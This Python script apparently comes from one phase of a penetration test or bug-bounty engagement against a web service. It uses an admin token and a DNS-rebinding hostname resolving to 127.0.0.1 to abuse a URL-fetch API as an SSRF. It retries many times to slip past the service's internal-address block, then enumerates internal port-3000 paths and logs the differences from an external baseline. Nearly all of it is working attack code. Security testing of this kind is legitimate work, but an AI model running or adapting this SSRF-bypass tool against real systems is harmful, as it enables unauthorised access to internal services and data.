#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase18 v2: external vs internal (:3000 via DNS-rebinding SSRF) GET status comparison.
Uses short client timeout so 15s upstream timeouts don't stall the sweep; 3 workers."""
import json, os, re, sys, time, threading, queue
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
HOST = "68f89c4b.7f000001.rbndr.us"
EV = os.path.join(HERE, "evidence")
OUT = os.path.join(EV, "p18_internal_enum.json")
external = json.load(open(os.path.join(EV, "p18_external_baseline.json"), encoding="utf-8"))
prev = {}
if os.path.exists(OUT):
    try:
        prev = (json.load(open(OUT, encoding="utf-8")) or {}).get("internal", {})
    except Exception:
        prev = {}
# only keep definitive previous results
internal = {k: v for k, v in prev.items() if v.get("status") is not None}
todo = [p for p in external if p not in internal]

def probe(path):
    tries = 0
    while tries < 25:
        tries += 1
        url = "http://%s:3000%s" % (HOST, path)
        try:
            r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=5)
        except Exception:
            continue
        if (r.get("status") or -1) < 0 or not (r.get("body") or b""):
            continue
        j = jbody(r, 1200)
        if not isinstance(j, dict) or "code" not in j:
            continue
        msg = str(j.get("msg") or "")
        if "不允许访问内网地址" in msg or "network timeout" in msg:
            continue
        if j.get("code") == 0:
            d = j.get("data") or {}
            return {"status": 200, "title": d.get("title"), "finalUrl": d.get("finalUrl"),
                    "source": d.get("source"), "tries": tries}
        m = re.search(r"状态码\s*(\d{3})", msg)
        if m:
            return {"status": int(m.group(1)), "msg": msg, "tries": tries}
        return {"status": None, "msg": msg, "tries": tries}
    return {"status": None, "msg": "no definitive response", "tries": tries}

lock = threading.Lock()
q = queue.Queue()
for p in todo:
    q.put(p)
counter = [0]

def worker():
    while True:
        try:
            p = q.get_nowait()
        except queue.Empty:
            return
        res = probe(p)
        ext = (external.get(p) or {}).get("status")
        with lock:
            internal[p] = res
            counter[0] += 1
            diff = " <== DIFF" if (res.get("status") and ext != res.get("status")) else ""
            print("[%d/%d] ext=%s int=%s tries=%s %s %s%s" % (
                counter[0], len(todo), ext, res.get("status"), res.get("tries"),
                (res.get("msg") or res.get("title") or "")[:90], p, diff), flush=True)
            if counter[0] % 10 == 0 or diff:
                json.dump({"external": external, "internal": internal}, open(OUT, "w", encoding="utf-8"),
                          ensure_ascii=False, indent=1)
        time.sleep(0.05)

ths = [threading.Thread(target=worker, daemon=True) for _ in range(3)]
for t in ths:
    t.start()
for t in ths:
    t.join()
json.dump({"external": external, "internal": internal}, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved", OUT, "total", len(internal), flush=True)
